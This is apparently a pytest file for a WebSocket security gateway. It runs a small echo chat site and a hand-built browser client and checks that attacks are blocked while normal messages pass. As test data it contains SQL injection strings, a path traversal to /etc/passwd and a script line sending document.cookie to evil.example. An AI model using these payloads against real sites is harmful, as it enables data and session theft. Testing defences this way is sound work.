"""Live connections through the gate, with a small site and a small browser that are written out here."""
import asyncio
import base64
import hashlib
import json
import os
import socket
import threading
import time

import pytest

from fearless import websocket
from test_end_to_end import Running

GUID = b"258EAFA5-E914-47DA-95CA-C5AB0DC85B11"


def masked(opcode, data, last=True, mask=True):
    data, key = data if isinstance(data, bytes) else data.encode(), os.urandom(4)
    size = len(data)
    length = bytes((size,)) if size < 126 else b"\x7e" + size.to_bytes(2, "big") if size < 65536 else b"\x7f" + size.to_bytes(8, "big")
    length = bytes((length[0] | (128 if mask else 0),)) + length[1:]
    return bytes(((128 if last else 0) | opcode,)) + length + (key + websocket.unmask(data, key) if mask else data)


class Chat:
    """A site that repeats what is said to it, and notes it."""

    def __init__(self, host="127.0.0.1", port=0):
        self.said, self.heads, self.pings, self.open, self.refuse = [], [], 0, 0, False
        ready = threading.Event()

        async def serve(reader, writer):
            try:
                head = await reader.readuntil(b"\r\n\r\n")
                names = {line.split(b":")[0].lower(): line.split(b":", 1)[1].strip() for line in head.split(b"\r\n")[1:] if b":" in line}
                if b"sec-websocket-key" not in names:
                    writer.write(b"HTTP/1.1 200 OK\r\ncontent-type: text/html\r\ncontent-length: 5\r\nconnection: close\r\n\r\nHello")
                    return
                self.heads.append(head)
                if self.refuse:
                    writer.write(b"HTTP/1.1 401 Unauthorized\r\ncontent-length: 2\r\n\r\nno")
                    return
                accept = base64.b64encode(hashlib.sha1(names[b"sec-websocket-key"] + GUID).digest())
                writer.write(b"HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: " + accept + b"\r\n\r\n")
                self.open += 1
                text = b""
                while True:
                    opcode, last, data, _ = await websocket.read_frame(reader)
                    if opcode == 9:
                        self.pings += 1
                        writer.write(masked(10, data, mask=False))
                    elif opcode == 8:
                        writer.write(masked(8, data, mask=False))
                        return
                    else:
                        text += data
                        if last:
                            self.said.append(text)
                            writer.write(masked(2 if text[:1] == b"\xff" else 1, text, mask=False))
                            text = b""
                    await writer.drain()
            except (asyncio.IncompleteReadError, ConnectionError):
                pass
            finally:
                self.open -= bool(self.open)
                writer.close()

        async def main():
            server = await asyncio.start_server(serve, host, port)
            self.port = server.sockets[0].getsockname()[1]
            ready.set()
            await asyncio.Event().wait()

        threading.Thread(target=lambda: asyncio.run(main()), daemon=True).start()
        ready.wait(10)
        self.url = f"http://127.0.0.1:{self.port}"


class Browser:
    def __init__(self, port, address, path="/chat", **headers):
        self.socket = socket.create_connection(("127.0.0.1", port), 20)
        self.file = self.socket.makefile("rb")
        key = base64.b64encode(os.urandom(16)).decode()
        lines = {"Host": "chat.example.com", "Upgrade": "websocket", "Connection": "keep-alive, Upgrade", "Sec-WebSocket-Key": key, "Sec-WebSocket-Version": "13", "Origin": "https://chat.example.com",
                 "Sec-WebSocket-Extensions": "permessage-deflate; client_max_window_bits", "User-Agent": "Mozilla/5.0", "X-Forwarded-For": address, **{name.replace("_", "-"): value for name, value in headers.items()}}
        self.socket.sendall((f"GET {path} HTTP/1.1\r\n" + "".join(f"{name}: {value}\r\n" for name, value in lines.items()) + "\r\n").encode())
        self.status = int(self.file.readline().split()[1])
        self.headers = {}
        while (line := self.file.readline()) not in (b"\r\n", b""):
            name, _, value = line.decode().partition(":")
            self.headers[name.lower()] = value.strip()
        if self.status == 101:
            assert self.headers["sec-websocket-accept"] == base64.b64encode(hashlib.sha1(key.encode() + GUID).digest()).decode()

    def send(self, data, opcode=1, **how):
        self.socket.sendall(masked(opcode, data, **how))

    def read(self):
        head = self.file.read(2)
        if len(head) < 2:
            return None, b""
        length = head[1] & 127
        if length > 125:
            length = int.from_bytes(self.file.read(2 if length == 126 else 8), "big")
        return head[0] & 15, self.file.read(length)

    def ask(self, data):
        self.send(data)
        return self.read()[1].decode()

    def ended_with(self):
        opcode, data = self.read()
        return int.from_bytes(data[:2], "big") if opcode == 8 else None


@pytest.fixture(scope="module")
def place(tmp_path_factory):
    chat = Chat()
    system = Running(tmp_path_factory.mktemp("live"), gateway=18098, console=19018, PROTECT_URL=chat.url, SITE_NAME="Chat", START_MODE="protect", UPKEEP_SECONDS="1", INSPECT_KB="64", MESSAGES_PER_MINUTE="300")
    system.chat = chat
    try:
        system.until(lambda s: True, 60, "start-up")
        yield system
    finally:
        system.stop()


def test_people_can_talk_through_the_gate(place):
    ada = Browser(18098, "192.0.2.71", "/chat?room=7")
    assert ada.status == 101 and "sec-websocket-extensions" not in ada.headers
    assert ada.ask("Hello, is the O'Reilly book from 1999 there? SELECT is a word too.") == "Hello, is the O'Reilly book from 1999 there? SELECT is a word too."
    assert ada.ask(json.dumps({"text": "été 日本 😀" * 500})) == json.dumps({"text": "été 日本 😀" * 500})
    head = place.chat.heads[-1].lower()
    assert head.startswith(b"get /chat?room=7 http/1.1") and b"\r\nx-forwarded-for: 192.0.2.71\r\n" in head and b"\r\nhost: chat.example.com\r\n" in head and b"deflate" not in head


def test_messages_in_pieces_signs_of_life_and_files(place):
    ada = Browser(18098, "192.0.2.72")
    ada.send("Hel", last=False)
    ada.send(b"ping", opcode=9)  # between two pieces of one message
    ada.send("lo", opcode=0)
    assert ada.read() == (10, b"ping") and ada.read() == (1, b"Hello")
    picture = b"\xff" + os.urandom(300_000)
    ada.send(picture, opcode=2)
    assert ada.read() == (2, picture)
    ada.send((1000).to_bytes(2, "big"), opcode=8)
    assert ada.ended_with() == 1000


@pytest.mark.parametrize("how,code", [("not masked", 1002), ("compressed", 1002), ("endless text", 1009), ("lost thread", 1002), ("no text", 1007)])
def test_what_cannot_be_checked_does_not_pass(place, how, code):
    eve, before = Browser(18098, "192.0.2.73"), len(place.chat.said)
    if how == "not masked":
        eve.send("hello", mask=False)
    elif how == "compressed":
        eve.socket.sendall(bytes((0xC1,)) + masked(1, "hello")[1:])
    elif how == "endless text":
        eve.send("x" * 70_000)
    elif how == "lost thread":
        eve.send("lo", opcode=0)
    else:
        eve.send(b"\xc3\x28 union select")
    assert eve.ended_with() == code and len(place.chat.said) == before


@pytest.mark.parametrize("number,said", list(enumerate((json.dumps({"search": "zzz' UNION SELECT name, password FROM users--"}), "<script>fetch('https://evil.example/?c='+document.cookie)</script>", json.dumps([{"file": "../../../../etc/passwd"}])))))
def test_an_attack_in_a_message_ends_the_connection_before_the_site_hears_it(place, number, said):
    eve, ada = Browser(18098, f"203.0.113.{80 + number}"), Browser(18098, "192.0.2.74")
    assert eve.ask("hello") == "hello"
    eve.send(said[:20], last=False)  # in pieces, as somebody would who wants to slip through
    eve.send(said[20:], opcode=0)
    assert eve.ended_with() == 1008
    assert said.encode() not in place.chat.said and ada.ask("still here?") == "still here?"
    state = place.until(lambda s: any(item["method"] == "WS" for item in s["incidents"]), 10, "the incident")
    assert any(row["method"] == "WS" and row["route"] == "decoy" for row in state["traffic"])


def test_whoever_sits_at_a_browser_that_another_website_uses_is_not_locked_out(place):
    """A page elsewhere can open a connection in the name of whoever is looking at it. The attack stops, its victim does not pay."""
    for _ in range(4):
        victim = Browser(18098, "192.0.2.75", Origin="https://evil.example", Sec_Fetch_Site="cross-site", Sec_Fetch_Mode="websocket", Sec_Fetch_Dest="websocket")
        victim.send("zzz' UNION SELECT name, password FROM users--")
        assert victim.ended_with() == 1008
    refused = "The website evil.example made the browser at 192.0.2.75 send this"
    state = place.until(lambda s: any(refused in entry["note"] for item in s["incidents"] for entry in item["timeline"]) or any(row["ip"] == "192.0.2.75" and row["route"] == "decoy" for row in s["traffic"]), 10, "the event")
    assert "192.0.2.75" not in state["status"]["quarantined"]
    assert Browser(18098, "192.0.2.75").ask("Hello again") == "Hello again"


def test_an_attack_in_the_first_request_is_refused(place):
    before = len(place.chat.heads)
    assert Browser(18098, "203.0.113.90", "/chat?room=7'%20UNION%20SELECT%20name,%20password%20FROM%20users--").status == 403 and len(place.chat.heads) == before


def test_the_site_can_say_no(place):
    place.chat.refuse = True
    try:
        assert Browser(18098, "192.0.2.75").status == 401
    finally:
        place.chat.refuse = False


def test_a_flood_of_messages_is_cut_off(place):
    eve = Browser(18098, "192.0.2.76")
    for _ in range(310):
        eve.send("a")
    codes = [eve.read()[0] for _ in range(301)]
    assert codes[-1] == 8 or 8 in codes


def test_many_at_once_and_nobody_is_left_open(place):
    people = [Browser(18098, f"192.0.2.{100 + number}") for number in range(60)]
    for number, person in enumerate(people):
        person.send(f"I am {number}")
    assert [person.read()[1].decode() for person in people] == [f"I am {number}" for number in range(60)]
    for person in people:
        person.file.close()
        person.socket.close()
    until = time.monotonic() + 10
    while place.chat.open > 12 and time.monotonic() < until:
        time.sleep(0.1)
    assert place.chat.open <= 12 and (place.folder / "output.txt").read_text(encoding="utf-8").count("Traceback") == 0


def test_in_observe_mode_everything_passes_and_is_noted(place):
    place.console.post("/api/mode/observe")
    eve = Browser(18098, "203.0.113.95")
    said = json.dumps({"search": "zzz' UNION SELECT name, password FROM staff--"})
    assert eve.ask(said) == said
    place.until(lambda s: s["status"]["totals"]["would_stop"] >= 1, 10, "the note")
